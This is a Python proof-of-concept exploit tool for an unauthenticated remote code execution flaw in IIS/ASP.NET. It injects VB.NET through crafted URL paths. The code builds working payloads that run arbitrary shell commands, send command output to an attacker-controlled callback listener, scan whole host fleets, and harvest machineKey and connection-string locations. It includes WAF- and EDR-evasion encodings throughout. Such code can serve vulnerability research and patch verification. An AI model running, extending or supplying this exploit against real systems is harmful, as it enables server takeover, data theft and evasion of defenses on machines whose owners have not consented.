#!/usr/bin/env python3
"""PoC for CVE-2026-142748 (NemesIIS): unauthenticated RCE in IIS + ASP.NET Framework.

Injects VB.NET into the source ASP.NET generates for a page; that code runs on
the server (as the app-pool identity) when IIS compiles the page.

All of the flags below are additive: with none of them the emitted request bytes
are unchanged from the original PoC (see the request_sha256 in --dry-run).

Modes:
  (default) harmless marker -> writes NEMESIIS-RCE:<hostname> to the response
  --check marker-only verdict + response attribution (400/403/404/500/NR);
              one attributed line per target, --json for a machine-readable form.
              Never weaponized: it sends no command.
  --tag N echo NEMESIIS-RCE:<N> in the body, where <N> travels in the request
              path -- lets another tool correlate a response with its own request
  --cmd "<c>" run a shell command; stdout is written back to the response
  --cmd "<c>" --callback http://you:8000/p
              run the command and exfiltrate stdout to your HTTP listener
              (blind proof of execution; use listener.py to catch it)
  --exec "<c>" two-request stable execution: request 1 spawns
              `cmd.exe /c <c> > <--exec-out> 2>&1` via Diagnostics.Process.Start
              with the exe/args in the X and Y headers (a dropped/no response is
              tolerated -- the process still runs), then request 2 reads
              <--exec-out> back in-band and prints it.
  --fleet HOSTS_FILE [--out TSV] [--workers N] [--delay S] [--check]
              paced, resumable batch marker check across a host list; reuses the
              cached-WinSxS / retry logic and writes a TSV plus HIT lines

cost/recall optimization; additive, default request bytes unchanged:

  --triage staged depth profile: depth 8 ONLY, then stop (carrier search on
                the base-rate-ordered list). Escalate by re-running with
                --exhaustive or explicit --dots.
  --exhaustive staged depth profile: exactly what `--dots 8,12,16` does today.
  --stats per-run request accounting: requests sent (incl. transport
                retries), carriers tried, depths used, cache winner reused,
                cached misses/depths skipped. Printed as a STATS line; folded
                into --json output as "stats".
  --profile PATH use a different profiles.json (default: the one next to this
                file) -- lets a run use a throwaway cache copy.

  Carrier search is now base-rate ordered: CARRIER_PRIORITY (measured fleet
  hits first, then the HackingLZ corpus order) ahead of the chronological
  WINSXS_DIRS order; within a run x86 carriers are tried before amd64, arm64
  last (--triage skips arm64 entirely unless --arch arm64 is requested; amd64
  is never removed -- an amd64-only carrier miss is a false-negative risk).
  The per-host profile additionally records HARD carrier misses
  ("miss": {"<scheme>|<vhost>": {"<winsxs name>": "404@8"}}); a cached miss is
  never re-probed at a covered depth on a later run (soft misses -- 5xx / NR /
  ERR / 200-no-marker -- are deliberately NOT cached).

delivery variants; all additive, default request bytes unchanged:

  --traversal-enc pctspace
                `..%20` traversal segments: "The %20 was added so that HTTP.sys
                leaves it alone" (VulnCheck RCA) -- HTTP.sys does not see a
                traversal, Windows normalization strips the trailing space and
                the segment pops one level. Expresses the traversal without
                any literal `..` and without any backslash (pair with
                --backslash-enc enc for a fully backslash-free request).
  --pad N / --pad-auto --webroot-len N
                explicit control of the s-pad segment (default 42, previously
                hardcoded and never varied): --pad sets it directly (0 omits
                the segment); --pad-auto scales it from the physical webroot
                length, pad = max(0, 42 - (webroot_len - 18)), the Searchlight
                webroot math (webroot + request path must pass 260 chars, so a
                long webroot needs less pad; Exchange /owa/auth at ~74 chars
                needs none).
  --split [--split-chars N]
                multi-segment payload split (q99266/cssxn iis2shell): the
                injected VB is packed into path segments of <=240 decoded chars
                (each continuation starting with U+2028, each non-final tail
                closed with a ' comment) for payloads that exceed the
                http.sys per-segment bound; traversal depth scales
                dots += n-1, backslash tail += 2(n-1). A payload that fits one
                segment stays byte-identical to the default form.
  --breakout-enc fullwidth
                U+FF02 (%EF%BC%82) as the VB string delimiter -- already
                present since , now codified defensively by Corelight
                sid 7709906 and the VulnCheck/Snort pcre family as a working
                third delimiter alongside U+201C/U+201D.

New in (impact demonstration + deep-webroot usability; all additive,
default request bytes unchanged):

  --harvest keys | secrets | all
                READ-ONLY post-RCE impact demonstration (standalone mode,
                same two-request exec-split machinery: request 1 spawns a
                read-only `dir`/`findstr`, requests 2+3 read the two temp
                files back; nothing is written outside those temp files).
                Models the confirmed ITW goals (Huntress Update #3, 12-10:
                the m15.dll RD-Web implant steals ASP.NET machineKeys
                INCLUDING the auto-generated ones -- which IIS persists per
                app in the registry -- to re-enter via ViewState forgery
                AFTER patching; CrowdStrike assesses stolen keys will be
                reused post-patch; the observed sweep is a findstr over the
                webroot).
                  keys every web.config under the app roots: does it
                          carry an EXPLICIT machineKey or rely on
                          AutoGenerate? Prints file path + mode + validation
                          alg only -- KEY MATERIAL IS NEVER PRINTED (the
                          values are redacted client-side before any output).
                  secrets the ITW command shape (findstr /s /i /n
                          "connectionString password machineKey
                          EncryptionKey DecryptionKey DATABASE_URL API_KEY"
                          over the roots): which file contains which class
                          of secret, with a ONE-LINE REDACTED context
                          (server/db/user kept, passwords and key values
                          redacted). /n instead of the ITW /m because the
                          context line is required; everything secret-class
                          is scrubbed before printing.
                  all both, sequentially, one JSON object with --json.
                Bare `--harvest` (no value) keeps the OLD meaning (cache the
                host's exact aspnet_webadmin names after a hit).
  --harvest-out PREFIX / --harvest-roots LIST / --harvest-names N
                temp prefix (default C:\\Windows\\Temp\\nrs_hv_ -> nrs_hv_o.txt
                / nrs_hv_e.txt), comma-separated app-root list (default
                C:\\inetpub), carrier cap (default 6, like --patch-names).
  --webroot-preset default|owa|rdweb|wsus
                known app webroot -> pad math (implies --pad-auto
                --webroot-len): default = C:\\inetpub\\wwwroot (18, the only
                LIVE-CALIBRATED length: the pad bisection proved pad 42
                at webroot-len 18); owa = Exchange /owa/auth (74, exact count
                of the V15 path, matching the Searchlight "~74"); rdweb =
                C:\\Windows\\Web\\RDWeb\\Pages (26); wsus = Update Services\\
                WebServices\\ClientWebService (61). owa/rdweb/wsus are
                ESTIMATES pending live calibration -- only `default` has a
                live-proven pad.
  --all-arch keep the arm64 carriers in --triage (they are normally skipped
                there: --triage is a depth-8 x86-first cost cut, so its sweep
                results are BLIND to arm64-only hosts; --all-arch or
                --arch arm64 closes that recall gap on request).
  --page-lang vb|none
                with --simple --page: precondition for the Gadget-C
                "existing page" variant. vb = the page declares VB; none =
                no Language directive (machine.config defaultLanguage=vb,
                so it still compiles as VB -- exactly why the WinSxS carrier
                works). Both produce identical request bytes; a C#-declared
                page (e.g. OWA logon.aspx) is NOT a valid Gadget-C target
                and the tool refuses --page-lang c# with that explanation.

New in (correctness fix + corpus-coverage awareness; all additive,
default request bytes unchanged):

  --harvest parse fix
                the line budget (HARVEST_PARSE_MAXLINES=400) truncated
                the RAW stream BEFORE parsing, so files=N was a function of
                the line budget, not of the matches (on a reference host the
                capped parse reported files=3 from a stream holding 71
                reportable real files). The parse input is now the WHOLE
                stream; the only caps left are per-REPORTING (one redacted
                context line per file, 160 chars per line) and hitting either
                sets truncated=true. Every KEYS-/SECRETS-VERDICT now carries
                scanned_lines and truncated (true iff a reporting cap
                discarded parsed material -- the files/apps count itself is
                never capped), in both the verdict line and --json. findstr
                lines whose "path" holds no backslash are binary-junk
                fragments parsed as pseudo path:N:content and are excluded
                (they are content, not files).
  --coverage OFFLINE standalone mode: print the carrier corpus coverage
                (netfx4-/netfx- families, versions held per family, and the
                IIS generations whose required netfx- 2.0/3.5 carrier is
                MISSING). Contacts nothing; exit 1 when any generation is
                MISSING.
  CORPUS-GAP verdict annotation
                --check reads the target's Server banner, maps the IIS
                version to its required netfx- Windows build and, when that
                generation has NO held carrier, appends an explicit note:
                a non-marker result there is VACUOUS (we could not have
                found the legacy-runtime lane), not tested-and-negative.
  --iis-version TOKEN
                --check: state the generation when the banner is absent
                ('8.0' or 'IIS/8.0'). Never guessed from a System.Web.dll
                version (that follows the .NET branch, not the OS build);
                an unmappable token reports coverage=unknown.

New in this revision (all additive; the default request bytes are unchanged):

  --patch-check
              read the on-disk System.Web.dll FileVersion (through the same exec
              machinery as --exec) and decide whether the host carries the Dec-2026
              .NET Framework fix. Fixed builds (KISA/KrCERT nttId 73307 matrix plus
              the MSRC-SUG Win11-26H2 row):
              3.5 branch 2.0.50727.8990/9077/9192, 4.7/4.7.1/4.7.2 branch 4.7.4152.0,
              4.8 branch 4.8.4813.0, 4.8.1 branch 4.8.9366.0, and 4.8.10011.x branch
              4.8.10011.0 (Win11 26H2 / KB5137299). A build below its
              branch's fixed build is UNPATCHED (the fix ships new builds); a branch
              the matrix does not list (e.g. 4.6.2) is UNKNOWN but still runs the
              vulnerable pipeline. Where the host is process-sandboxed (so exec
              cannot run) the verdict is UNKNOWN. --json for a machine-readable form.
  --exec-split "<c>"
              like --exec, but the spawned command writes stdout and stderr to TWO
              separate files (<--exec-split-out>o.txt / e.txt) and both are read back,
              instead of the classic `> f 2>&1`. Rationale (CN intel): a single
              `2>&1` redirect is a recognisable EDR webshell signature.
  --query-cmd carry the --cmd / --exec command in the query string (?q=...) instead of
              the X / Y headers; the injected VB reads HttpContext.Current.Request("q").
              The query has no http.sys segment/length limit and survives front ends
              that strip request headers (CN intel).
  --disclose PATH
              READ-ONLY source-code disclosure (Searchlight second-order bug #1): the
              *.js StaticFileHandler is confused into serving the physical path of a
              .aspx file (path-info length miscalc), so the response body is that file's
              source. Prints the source bounded to --disclose-bytes (default 4096) plus
              the full length; --json for a machine-readable form. Strictly a GET.
  --sidestep (alias --maxlen-bypass)
              single-request in-band execution: with --exec / --exec-split, instead of
              the two-request Process.Start (spawn, then read the temp file back), run
              `cmd /c <cmd> > %TEMP%\\o` synchronously with Shell(...,Wait=True) and reflect
              the output in the SAME response. The injected VB is kept under the host's
              http.sys UrlSegmentMaxLength budget -- the Searchlight maxUrlLength sidestep
              is an ASP.NET-level trick and does NOT lift that kernel limit (a raw 400/404 response is the signal). The command is embedded in the request
              path, so it must not contain ' \\ " < > | % ? or /; an unsafe command falls
              back to the two-request --exec path automatically.

Carrier caveat (WinSxS default.aspx, static note only -- no file-read probe):
  On ISO / install.wim installs the carrier page is a ~1644-byte DCS blob (magic
  b"header DCS\\x01") with no Language directive, so ASP.NET compiles it as VB.NET and
  it is usable. On `.NET offline (NDP48.exe)` installs the same-named file is ~4349
  bytes of plaintext and is NOT usable as a VB carrier (compiles/behaves as C# or is
  rejected). --check --verbose prints this note; --check --json carries it as
  carrier_note.

Standard library only. For authorized testing only.
"""

import argparse
import base64
import hashlib
import json
import os
import random
import re
import socket
import ssl
import string
import sys
import time
import uuid
from urllib.parse import quote, unquote, urlsplit

LS = "%E2%80%A8" # U+2028 line separator: ends the #ExternalSource line
LQ = "%E2%80%9C" # U+201C / U+201D open and close VB.NET string literals and are
RQ = "%E2%80%9D" # legal in Windows file names, unlike the ASCII double quote

# --------------------------------------------------------------------------- #
# WAF-evasion encodings #
# --------------------------------------------------------------------------- #
# The exploit needs three things an inline filter can block: the traversal dots,
# the backslash traversal, and the curly-quote / line-separator breakout chars.
# IIS/ASP.NET and most WAFs decode differently (a WAF usually decodes %XX but not
# IIS's %u form; overlong/fullwidth UTF-8 may survive both), so the same exploit
# can be re-encoded around whatever a given filter blocks. Select one form per
# family with --traversal-enc / --backslash-enc / --breakout-enc.
#
# LIVE-VERIFIED (2026-12-09, IIS 8.5 / .NET 4.x, marker mode):
# WORKS : traversal dot-enc (%2e%2e%2e); breakout fullwidth (U+FF02); para (U+2029)
# FAILS : traversal u-escape (%u002e) and overlong (%c0%ae) -> IIS rejects them
# (still offered: they may pass a WAF and be decoded by a non-IIS front)
TRAVERSAL = "..." # default; replaced by apply_encodings()
BACKSLASH = "\\.." # default; replaced by apply_encodings()
TRAVERSAL_ENCODINGS = {
    "raw": "...", # literal three-dot (IIS collapses)
    "dot-enc": "%2e%2e%2e", # percent-encoded dots
    "u-escape": "%u002e%u002e%u002e", # IIS %u escape (WAFs often skip)
    "overlong": "%c0%ae%c0%ae%c0%ae", # overlong UTF-8 dot (lenient decoders)
    "fullwidth": "%ef%bc%8e%ef%bc%8e%ef%bc%8e", # U+FF0E fullwidth full stop
    # (VulnCheck RCA, 2026-12-10): "The %20 was added so that HTTP.sys
    # leaves it alone" -- HTTP.sys does not recognise ..%20 as a traversal, so
    # it neither collapses nor rejects it; Windows path normalisation then
    # strips the trailing space and the segment pops one level like a plain ..
    # (no Switch.System.IO.UseLegacyPathHandling needed, no literal dots, and it
    # lets the traversal be expressed without any backslash: combine with
    # --backslash-enc enc to keep raw \ out of the tail too). Known-page variant
    # of the same primitive: --simple, which already sends /..%20/.
    "pctspace": "..%20",
}
BACKSLASH_ENCODINGS = {
    "raw": "\\..",
    "enc": "%5c..",
    "u-escape": "%u005c..",
}
BREAKOUT_ENCODINGS = { # (left quote, right quote, line separator)
    "raw": ("%E2%80%9C", "%E2%80%9D", "%E2%80%A8"), # U+201C / U+201D / U+2028
    "u-escape": ("%u201c", "%u201d", "%u2028"), # IIS %u forms
    # U+FF02 fullwidth quote: a THIRD working VB string delimiter alongside
    # U+201C/U+201D -- codified defensively by Corelight sid 7709906 (separate
    # %EF%BC%82 signature, repo live 2026-12-09) and by the VulnCheck/Snort
    # pcre family covering quotes %E2%80%9[CD]|%EF%BC%82. Live-verified 12-09
    # (marker 200 on the control host, see the WORKS note above).
    "fullwidth": ("%EF%BC%82", "%EF%BC%82", "%E2%80%A8"),
    "para": ("%E2%80%9C", "%E2%80%9D", "%E2%80%A9"), # U+2029 paragraph sep
}


def apply_encodings(breakout="raw", traversal="raw", backslash="raw"):
    """Switch the module-level breakout chars and traversal forms in place."""
    global LQ, RQ, LS, TRAVERSAL, BACKSLASH
    LQ, RQ, LS = BREAKOUT_ENCODINGS[breakout]
    TRAVERSAL = TRAVERSAL_ENCODINGS[traversal]
    BACKSLASH = BACKSLASH_ENCODINGS[backslash]


# The marker is written in two halves, so a server that only echoes the request
# URL in an error page can never produce it.
_SAFE = "().,=:[]-_+'" # VB syntax chars we keep literal in the URL path


def _q(fragment):
    """URL-encode one VB-source fragment. Space -> %20, # -> %23, / -> %2F."""
    return quote(fragment, safe=_SAFE)


def _lit(text):
    """A VB.NET string literal, delimited by curly quotes (ASCII " is blocked)."""
    return LQ + _q(text) + RQ


def _b64url(data):
    return base64.b64encode(data).decode().replace("+", "-").replace("/", "_")


# VB helper: base64url -> plain text without writing '/', '+', '_', '-' literally
# (a '/' in the injected region would add a path segment and break the traversal).
_B64DECODE = ".Replace(Chr(45),Chr(43)).Replace(Chr(95),Chr(47))"


def _body_header_cmd(nonce):
    """Body for --header-cmd: aliased context, command carried in the X header, a
    marker written before the output. 251 decoded chars (fits the http.sys segment
    budget). No literal '+' or '/' appears, both of which corrupt the traversal."""
    return [
        ":" + RQ + ",1)",
        _q("#If P=0"),
        _q("End Sub"),
        _q("Shared Sub New"),
        _q("Dim c=HttpContext.Current"),
        _q("Dim r=c.Response"),
        _q("r.Write(") + _lit("NEMESIIS-RCE:") + _q(")"),
        _q("r.Write(CreateObject(") + _lit("WScript.Shell")
        + _q(").Exec(c.Request.Headers(") + _lit("X") + _q(")).StdOut.ReadAll)"),
        _q("r.Flush"),
        _q("r.End"),
        _q("End Sub"),
        _q("Sub R(__ctrl)"),
        _q("#Const P=1"),
        _q("#EndIf"),
        "'" + nonce,
    ]


def _query_redirect(cmd):
    """The `&q=<urlencoded command>` fragment appended to an exploit URL. The
    command rides in the query string, which http.sys does not length-limit and
    which survives front ends that strip the X/Y headers (CN intel). The injected
    VB reads it back after URL-decoding via HttpContext.Current.Request("q")."""
    return "&q=" + quote(cmd, safe="")


def _body_query_proc(nonce):
    """--query-cmd: spawn cmd.exe with the full argument string (the command plus
    any redirection) taken from the query (?q=...), not the X/Y headers. The injected
    VB reads HttpContext.Current.Request("q"). Blind, exactly like the header-based
    --proc spawn; the output is read back in a second request. This mirrors the CN
    `13337356453` technique (Process.Start with the request-carried command, output
    to a temp file, read back) -- the query has no http.sys segment/length limit and
    survives front ends that strip request headers."""
    return [
        ":" + RQ + ",1)",
        _q("#If P=0"),
        _q("End Sub"),
        _q("Shared Sub New"),
        _q("Dim r=HttpContext.Current.Response"),
        _q("Diagnostics.Process.Start(") + _lit("cmd.exe")
        + _q(",HttpContext.Current.Request(") + _lit("q") + _q("))"),
        _q("r.Flush"),
        _q("r.End"),
        _q("End Sub"),
        _q("Sub R(__ctrl)"),
        _q("#Const P=1"),
        _q("#EndIf"),
        "'" + nonce,
    ]


def _marker_stmts(tag=None):
    """The two-half marker write plus its payload. Default writes the machine name
    (unchanged); --tag substitutes a literal echoed from the request path so a
    caller can correlate the response with the exact request it sent."""
    tail = (_q("r.Write(") + _lit(tag) + _q(")")) if tag \
        else _q("r.Write(System.Environment.MachineName)")
    return [
        _q("r.Write(") + _lit("NEMESIIS-R") + _q(")"),
        _q("r.Write(") + _lit("CE:") + _q(")"),
        tail,
    ]


def build_body(nonce, cmd=None, callback=None, compact=False, header_cmd=False, proc=False,
               tag=None):
    """VB.NET statements (U+2028 separated) that replace the #ExternalSource
    file name. The injected Shared Sub New runs at compile time.

    compact=True builds a minimal payload that fits http.sys
    UrlSegmentMaxLength (260) when the site enforces it (see README).
    tag, when set, replaces the reflected machine name with a literal tag so the
    response body carries NEMESIIS-RCE:<tag> (the tag travels in the request path)."""
    if cmd and header_cmd:
        return _body_header_cmd(nonce)
    stmts = [
        ":" + RQ + ",1)", # close #ExternalSource("...",1)
        _q("#If P=0"),
        _q("End Sub"),
        _q("Shared Sub New"),
        _q("Dim r=HttpContext.Current.Response"),
    ]

    if cmd and proc:
        # Non-COM execution (cssxn technique): spawn exe (header X) with args (header Y).
        # Blind (no stdout reflected), but works where WScript.Shell COM is blocked.
        stmts += [
            _q("Diagnostics.Process.Start(HttpContext.Current.Request.Headers(") + _lit("X")
            + _q("),HttpContext.Current.Request.Headers(") + _lit("Y") + _q("))"),
        ]
    elif cmd and compact:
        # ~240 decoded chars: HttpContext.Current.Server COM Exec + reflected stdout.
        stmts += [
            _q("r.Write(HttpContext.Current.Server.CreateObject(") + _lit("WScript.Shell")
            + _q(").Exec(") + _lit("cmd ") + _q("&Chr(47)&") + _lit("c " + cmd)
            + _q(").StdOut.ReadAll)"),
        ]
    elif cmd:
        lines = [
            _q("Dim b=System.Convert.FromBase64String(") + _lit(_b64url(cmd.encode())) + _q(_B64DECODE + ")"),
            _q("Dim c=System.Text.Encoding.UTF8.GetString(b)"),
            _q("Dim p=New System.Diagnostics.Process"),
            _q("Dim s=New System.Diagnostics.ProcessStartInfo"),
            _q("s.FileName=") + _lit("cmd.exe"),
            _q("s.Arguments=Chr(47)&") + _lit("c ") + _q("&c"), # "/c " + cmd
            _q("s.UseShellExecute=False"),
            _q("s.RedirectStandardOutput=True"),
            _q("s.CreateNoWindow=True"),
            _q("p.StartInfo=s"),
            _q("p.Start()"),
            _q("Dim o=p.StandardOutput.ReadToEnd()"),
            _q("p.WaitForExit()"),
        ]
        if callback:
            cb = callback + ("&d=" if "?" in callback else "?d=")
            lines += [
                _q("Dim q=System.Convert.FromBase64String(") + _lit(_b64url(cb.encode())) + _q(_B64DECODE + ")"),
                _q("Dim u=System.Text.Encoding.UTF8.GetString(q)"),
                _q("New System.Net.WebClient().DownloadString(u&System.Uri.EscapeDataString(o))"),
            ]
        else:
            lines += [_q("r.Write(o)")]
        # still emit the marker so a reflected response confirms execution too
        lines += _marker_stmts(tag)
        stmts += lines
    else:
        stmts += _marker_stmts(tag)

    stmts += [
        _q("r.Flush"), # push the marker to the client before the request is ended
        _q("r.End"),
        _q("End Sub"),
        _q("Sub R(__ctrl)"),
        _q("#Const P=1"),
        _q("#EndIf"),
        _q("'" + nonce), # trailing VB comment -> fresh page each run
    ]
    return stmts


# --------------------------------------------------------------------------- #
# Carrier corpus #
# --------------------------------------------------------------------------- #
# The corpus lives in data/carriers.txt (data, not code) and is loaded by
# .carriers. Re-exported here so the rest of this module is unchanged: the
# names, the priority sequence and the ordering helpers are identical to the
# ones this module previously defined inline. Equivalence is asserted by
# tests/test_equivalence.py.
from .carriers import (  # noqa: F401
    _ARCH_PREFIXES,
    CARRIER_HACKINGLZ_ORDER,
    CARRIER_HITS,
    CARRIER_PRIORITY,
    CARRIER_WINSXS_DELTA,
    PROVENANCE,
    WINSXS_DIRS,
    arch_of,
    by_family,
    corpus_stats,
    family_of,
    order_by_arch_stage,
    order_by_priority,
    order_for_banner,
    version_of,
)
from .carriers import load as load_carriers

# --------------------------------------------------------------------------- #
# corpus-coverage awareness (the netfx- generation gap) #
# --------------------------------------------------------------------------- #
# WINSXS_DIRS holds two carrier families, and they are versioned differently:
# netfx4- ASP.NET 4.x -- INSTALLABLE on any Windows generation; the folder
# token is the .NET build (4.0.*). A 4.6.2+ install exists on most
# hosts, so held 4.0.* carriers can plausibly resolve anywhere.
# netfx- ASP.NET 2.0/3.5 -- IN-BOX, shipped with the OS; the folder token
# is the WINDOWS build (6.1.7600.16385 = 2008R2 RTM, 6.3.9600.16384
# = 2012 R2, 10.0.14393.0 = Server 2016, ...). .NET 2.0/3.5 has NO
# Switch.System.IO.UseLegacyPathHandling: legacy path handling is
# always ON, so a 2.0/3.5 app pool is the MOST exploitable
# generation -- and the one whose carrier depends on the target's
# exact Windows build.
# Consequence this section makes visible: a host whose generation has no held
# netfx- carrier can NEVER produce a legacy-runtime marker with this corpus.
# A non-marker verdict on such a host must therefore be read as VACUOUS for
# the 2.0/3.5 lane (we could not have found it), not as tested-and-negative.
# Held netfx- builds at 6.1.7600.16385, 6.3.9600.16384, 10.0.14393.0,
# 10.0.17134.1, 10.0.19041.1, 10.0.22621.1 -- nothing for 2003/2008/2008R2
# SP1/2012. The missing names are a SEPARATE harvest task; this section only
# reports the gap, it does not close it.

# IIS banner version -> (required netfx- build-token prefix, OS generation
# label, honest caveat). IIS version is 1:1 with the OS generation, and the
# in-box netfx- folder token is the OS build. The 6.0.3790 token for 2003
# follows the documented corpus-gap spec (Server 2003 is NT 5.2 build 3790);
# no held name matches either form, so the MISSING verdict is unaffected.
# 10.0 covers every 2016+ build: the banner cannot pin the exact one.
IIS_NETFX_REQUIRED = (
    ("6.0", "6.0.3790", "Windows Server 2003",
     "Server 2003 is NT 5.2 build 3790; the 6.0.3790 token follows the "
     "documented corpus-gap spec -- no held netfx- name matches either "
     "the 6.0.3790 or the 5.2.3790 form"),
    ("7.0", "6.0.6002", "Windows Server 2008", ""),
    ("7.5", "6.1.7601", "Windows Server 2008 R2 SP1",
     "held sibling 6.1.7600.16385 is the RTM build, not SP1; the RTM folder "
     "MAY survive an SP1 install in the component store -- untested, so the "
     "required token is still counted MISSING"),
    ("8.0", "6.2.9200", "Windows Server 2012", ""),
    ("8.5", "6.3.9600", "Windows Server 2012 R2", ""),
    ("10.0", "10.0.", "Windows Server 2016/2019/2022/2025",
     "the banner cannot pin the build: held 10.0.* are 14393 (Server 2016) "
     "plus the client builds 17134/19041/22621; Server 2019 (17763), 2022 "
     "(20348) and 2025 (26100) builds are NOT held -- an exact-build miss is "
     "still possible on those"),
)

_NETFX_NAME_RE = re.compile(
    r"^(x86|amd64|arm64)_netfx-aspnet_webadmin_[0-9a-f]+_(\d+(?:\.\d+){1,3})_none_")
_NETFX4_NAME_RE = re.compile(
    r"^(x86|amd64|arm64)_netfx4-aspnet_webadmin_[0-9a-f]+_(\d+(?:\.\d+){1,3})_none_")


def held_versions(family_re):
    """{version token: [arch, ...]} for the held carrier names of one family
    (netfx- = 2.0/3.5 in-box, netfx4- = 4.x installable). Arch order follows
    WINSXS_DIRS encounter order."""
    out = {}
    for name in WINSXS_DIRS:
        m = family_re.match(name)
        if m:
            out.setdefault(m.group(2), []).append(m.group(1))
    return out


def _version_key(token):
    return tuple(int(p) for p in token.split("."))


def iis_from_server(value):
    """IIS banner token ('8.0') from a Server header value such as
    'Microsoft-IIS/8.0' (or a bare 'IIS/8.0'); '' when no IIS version is
    present. A System.Web.dll / X-AspNet-Version value is deliberately NOT
    accepted here: it follows the .NET branch, not the OS build."""
    m = re.search(r"(?i)\biis\s*/\s*([0-9]+(?:\.[0-9]+)?)", value or "")
    return m.group(1) if m else ""


def coverage_for_iis(iis_token):
    """Corpus-coverage verdict for one IIS banner token ('8.0').

    Returns None when the token has no generation mapping (IIS 5.x, an
    unknown token); otherwise a dict:
      iis / os / netfx_build the mapping itself (netfx_build is the required
                              token, displayed as '10.0.x' for the prefix row)
      held True iff a held netfx- version matches the
                              required build prefix
      held_versions the matching held tokens ([] when MISSING)
      gap_note the verdict annotation sentence for the MISSING
                              case (unused when held)
      caveat honest limitation of the row, '' when none
    This is a pure static lookup over WINSXS_DIRS -- no traffic, no guessing."""
    for token, prefix, label, caveat in IIS_NETFX_REQUIRED:
        if token != (iis_token or ""):
            continue
        held = held_versions(_NETFX_NAME_RE)
        matching = {v: a for v, a in held.items() if v.startswith(prefix)}
        build = prefix + "x" if prefix.endswith(".") else prefix
        gap_note = ("CORPUS-GAP: target is IIS/%s (%s, netfx- %s) and no matching "
                    "carrier is held -- a legacy-runtime (2.0/3.5) result here "
                    "would be VACUOUS (only the .NET 4.x lane, held netfx4- "
                    "carriers, can have been tested)" % (token, label, build))
        return {"iis": token, "os": label, "netfx_build": build,
                "held": bool(matching), "held_versions": sorted(matching),
                "gap_note": gap_note, "caveat": caveat}
    return None


def run_selftest(args=None):
    """Verify this installation offline: data parses, requests build, and the
    bytes match the digests frozen at release.

    Answers the question someone has after `pip install` -- "is this working?" --
    without pointing it at a host. Also catches a corrupted or partially-installed
    data file, and a corpus edited in a way that changed request construction.
    Contacts nothing.
    """
    problems = []
    print("SELFTEST nemesiis %s" % _PKG_VERSION)

    carriers_n = len(WINSXS_DIRS)
    print("  data file      : %d carriers, %d netfx- / %d netfx4-"
          % (carriers_n, len(by_family("netfx")), len(by_family("netfx4"))))
    if carriers_n == 0:
        problems.append("carrier data file is empty")

    fixture = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                           "data", "golden_requests.json")
    if not os.path.exists(fixture):
        problems.append("golden fixture missing: %s" % fixture)
    else:
        import hashlib as _hl
        import json as _json
        data = _json.load(open(fixture, encoding="utf-8"))
        consts = {"marker": {}, "cmd": {"cmd": "whoami"}, "compact": {"compact": True},
                  "header-cmd": {"header_cmd": True}, "proc": {"proc": True}}
        checked = bad = 0
        for case in data["cases"]:
            kind = case[0]
            try:
                if kind == "enc":
                    _, car, brk, trv, bsl, want = case
                    apply_encodings(brk, trv, bsl)
                    try:
                        req = build_request("https://example.invalid",
                                            path_universal(car, build_body("a1b2c3d4"),
                                                           "UniqXy", dots=8, pad=42))[3]
                    finally:
                        apply_encodings("raw", "raw", "raw")
                elif kind == "depth":
                    _, car, dots, pad, want = case
                    req = build_request("https://example.invalid",
                                        path_universal(car, build_body("a1b2c3d4"),
                                                       "UniqXy", dots=dots, pad=pad))[3]
                elif kind == "body":
                    _, car, name, want = case
                    req = build_request("https://example.invalid",
                                        path_universal(car, build_body("a1b2c3d4",
                                                                       **consts[name]),
                                                       "UniqXy"))[3]
                else:
                    continue
            except Exception as error:
                problems.append("%s case failed to build: %s" % (kind, error))
                bad += 1
                continue
            got = _hl.sha256(re.sub(r"[0-9a-f]{8}", "NONCE",
                                    req.decode("latin1")).encode()).hexdigest()
            checked += 1
            if got != want:
                bad += 1
        print("  request digests: %d checked, %d mismatched" % (checked, bad))
        if bad:
            problems.append("%d request digest(s) do not match the release -- "
                            "the exploit bytes have changed" % bad)

    print("  python         : %s" % sys.version.split()[0])
    if problems:
        for p_ in problems:
            print("  FAIL: " + p_)
        print("SELFTEST-VERDICT problems=%d" % len(problems))
        return 1
    print("SELFTEST-VERDICT ok=1 note=installation healthy; no network was contacted")
    return 0


def run_coverage(args=None):
    """--coverage: offline corpus-coverage report. Contacts NOTHING -- it reads
    WINSXS_DIRS and the IIS->build mapping only. Prints the two carrier
    families with the versions held, then every mapped IIS generation with its
    required netfx- token and a HELD/MISSING verdict. Exit 1 when any
    generation is MISSING (machine-checkable corpus-completeness gate), 0 when
    all are held. --iis-version TOKEN (optional) prints that one generation's
    detail row at the end."""
    netfx = held_versions(_NETFX_NAME_RE)
    netfx4 = held_versions(_NETFX4_NAME_RE)
    arch_counts = {}
    for name in WINSXS_DIRS:
        arch = name.split("_", 1)[0]
        arch_counts[arch] = arch_counts.get(arch, 0) + 1
    print("CORPUS coverage (offline; nothing is contacted): %d WinSxS carrier "
          "names held (%s)" % (len(WINSXS_DIRS),
                               ", ".join("%d %s" % (arch_counts[a], a)
                                         for a in ("x86", "amd64", "arm64")
                                         if a in arch_counts)))
    print()
    print("family netfx- = ASP.NET 2.0/3.5, IN-BOX on the OS, folder versioned by")
    print("WINDOWS build. No Switch.System.IO.UseLegacyPathHandling exists in")
    print("2.0/3.5, so legacy path handling is always ON -- the MOST exploitable")
    print("generation, and the one whose carrier needs the target's exact build:")
    if netfx:
        for version in sorted(netfx, key=_version_key):
            print("  %-18s (%s)" % (version, ",".join(netfx[version])))
    else:
        print("  (none held)")
    print()
    print("family netfx4- = ASP.NET 4.x, INSTALLABLE on any generation, folder")
    print("versioned by .NET build (a 4.6.2+ install can exist on any host):")
    for version in sorted(netfx4, key=_version_key):
        print("  %-18s (%s)" % (version, ",".join(netfx4[version])))
    print()
    print("IIS banner -> required netfx- carrier (2.0/3.5 in-box) -> HELD/MISSING:")
    missing = []
    for token, prefix, label, caveat in IIS_NETFX_REQUIRED:
        cov = coverage_for_iis(token)
        if not cov["held"]:
            missing.append(token)
        line = " IIS/%-5s %-38s netfx- %-8s %s" % (
            token, label, cov["netfx_build"],
            "HELD (" + ", ".join(cov["held_versions"]) + ")"
            if cov["held"] else "MISSING")
        print(line)
        if caveat:
            print("      caveat: " + caveat)
    print()
    if missing:
        print("generations with NO held netfx- carrier: %s"
              % ", ".join("IIS/" + t for t in missing))
        print("a non-marker verdict on such a host is VACUOUS for the 2.0/3.5")
        print("lane: reported clean not because it was tested, but because no")
        print("carrier existed to test it with. --check annotates these targets")
        print("with a CORPUS-GAP note; harvesting the missing names is a separate")
        print("task and is NOT done by this revision.")
    else:
        print("every mapped IIS generation has a held netfx- carrier.")
